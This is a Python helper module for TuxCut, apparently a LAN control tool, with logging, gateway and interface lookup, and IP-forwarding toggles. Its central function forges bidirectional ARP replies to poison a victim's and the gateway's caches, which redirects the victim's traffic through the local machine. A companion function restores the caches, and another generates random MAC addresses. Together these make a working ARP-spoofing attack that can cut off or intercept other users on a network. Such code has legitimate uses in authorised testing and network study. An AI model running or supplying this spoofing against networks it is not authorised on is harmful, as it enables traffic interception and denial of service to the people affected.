"""
Utility and networking helpers for TuxCut server.
Provides ARP packet generation, gateway resolution, and network operations.
"""

import os
from pathlib import Path
import sys
import subprocess as sp
import logging
import random
from typing import Dict, Any, Optional
from scapy.all import send, ARP, get_if_addr, get_if_hwaddr
import netifaces

from security import is_valid_ip, is_valid_mac, is_valid_iface, safe_subprocess_run
from network_discovery import get_default_gateway, resolve_hostname, get_interface_network

LOG_DIR = "/var/log/tuxcut"
log_file = None
try:
    if not os.path.isdir(LOG_DIR):
        os.makedirs(LOG_DIR, exist_ok=True)
    log_file = os.path.join(LOG_DIR, "tuxcut.log")
    server_log = Path(log_file)
    server_log.touch(exist_ok=True)
    server_log.chmod(0o640)
except Exception:
    fallback_dir = os.path.expanduser("~/.tuxcut")
    os.makedirs(fallback_dir, exist_ok=True)
    log_file = os.path.join(fallback_dir, "tuxcutd.log")

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger("tuxcut-server")
if log_file:
    try:
        handler = logging.FileHandler(log_file)
        formatter = logging.Formatter("%(asctime)s - %(name)s - %(levelname)s - %(message)s")
        handler.setFormatter(formatter)
        root_logger = logging.getLogger()
        if not any(isinstance(h, logging.FileHandler) and getattr(h, "baseFilename", None) == os.path.abspath(log_file) for h in root_logger.handlers):
            root_logger.addHandler(handler)
    except Exception:
        pass


def get_hostname(ip: str) -> str:
    """Resolve IP to hostname with caching/timeout."""
    return resolve_hostname(ip)


def get_default_gw() -> Dict[str, Any]:
    """Retrieve default gateway details."""
    return get_default_gateway()


def get_my(iface: str) -> Dict[str, Any]:
    """Find IP, MAC, hostname, and CIDR network for given interface."""
    my = {"ip": "", "mac": "", "hostname": "", "network_cidr": ""}
    if not is_valid_iface(iface):
        return my
    try:
        my_ip = get_if_addr(iface)
        my["ip"] = my_ip
        my["mac"] = get_if_hwaddr(iface)
        my["hostname"] = resolve_hostname(my_ip)
        net = get_interface_network(iface)
        if net:
            my["network_cidr"] = str(net)
        logger.info("My info retrieved: %s on %s", my["ip"], iface)
    except Exception as e:
        logger.error("Failed getting interface details for %s: %s", iface, e, exc_info=True)
    return my


def enable_ip_forward() -> bool:
    """Enable kernel IPv4 packet forwarding."""
    try:
        sp.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], check=True, capture_output=True)
        logger.info("IP forwarding Enabled")
        return True
    except Exception as e:
        logger.error("Failed to enable IP forward: %s", e)
        return False


def disable_ip_forward() -> bool:
    """Disable kernel IPv4 packet forwarding."""
    try:
        sp.run(["sysctl", "-w", "net.ipv4.ip_forward=0"], check=True, capture_output=True)
        logger.info("IP forwarding Disabled")
        return True
    except Exception as e:
        logger.error("Failed to disable IP forward: %s", e)
        return False


def arp_spoof(victim: Dict[str, Any]) -> None:
    """Send bidirectional forged ARP replies (is-at) to redirect victim traffic."""
    victim_ip = victim.get("ip")
    victim_mac = victim.get("mac")
    if not is_valid_ip(victim_ip) or not is_valid_mac(victim_mac):
        logger.warning("Cannot spoof: invalid victim specification %s", victim)
        return

    gw = get_default_gw()
    if not gw or not gw.get("iface") or not gw.get("ip") or not gw.get("mac"):
        logger.warning("Cannot spoof: gateway information incomplete")
        return

    my = get_my(gw["iface"])
    if not my.get("mac"):
        logger.warning("Cannot spoof: local MAC address missing")
        return

    # Forge packet to victim: claiming GW IP has our MAC
    to_victim = ARP()
    to_victim.op = 2
    to_victim.psrc = gw["ip"]
    to_victim.hwsrc = my["mac"]
    to_victim.pdst = victim_ip
    to_victim.hwdst = victim_mac

    # Forge packet to gateway: claiming Victim IP has our MAC
    to_gw = ARP()
    to_gw.op = 2
    to_gw.psrc = victim_ip
    to_gw.hwsrc = my["mac"]
    to_gw.pdst = gw["ip"]
    to_gw.hwdst = gw["mac"]

    try:
        send(to_victim, count=3, verbose=False)
        send(to_gw, count=3, verbose=False)
        logger.debug("Spoofed packets sent for victim %s", victim_ip)
    except Exception as e:
        logger.error("Error sending spoof packets to %s: %s", victim_ip, e)


def arp_unspoof(victim: Dict[str, Any]) -> None:
    """Send corrective ARP replies to restore real gateway and victim mappings."""
    victim_ip = victim.get("ip")
    victim_mac = victim.get("mac")
    if not is_valid_ip(victim_ip) or not is_valid_mac(victim_mac):
        logger.warning("Cannot un-spoof %s: victim IP or MAC missing/invalid", victim_ip)
        return

    gw = get_default_gw()
    if not gw or not gw.get("ip") or not gw.get("mac"):
        logger.warning("Cannot un-spoof: gateway information incomplete")
        return

    # Restore victim's cache with real gateway MAC
    to_victim = ARP()
    to_victim.op = 2
    to_victim.psrc = gw["ip"]
    to_victim.hwsrc = gw["mac"]
    to_victim.pdst = victim_ip
    to_victim.hwdst = victim_mac

    # Restore gateway's cache with real victim MAC
    to_gw = ARP()
    to_gw.op = 2
    to_gw.psrc = victim_ip
    to_gw.hwsrc = victim_mac
    to_gw.pdst = gw["ip"]
    to_gw.hwdst = gw["mac"]

    try:
        send(to_victim, count=5, verbose=False)
        send(to_gw, count=5, verbose=False)
        logger.info("Restored ARP cache for host %s", victim_ip)
    except Exception as e:
        logger.error("Error restoring ARP cache for %s: %s", victim_ip, e)


def generate_mac() -> str:
    """Generate a random unicast, locally administered MAC address."""
    return ":".join(map(lambda x: "%02x" % x, [
        0x00,
        random.randint(0x00, 0x7F),
        random.randint(0x00, 0x7F),
        random.randint(0x00, 0x7F),
        random.randint(0x00, 0xFF),
        random.randint(0x00, 0xFF)
    ]))
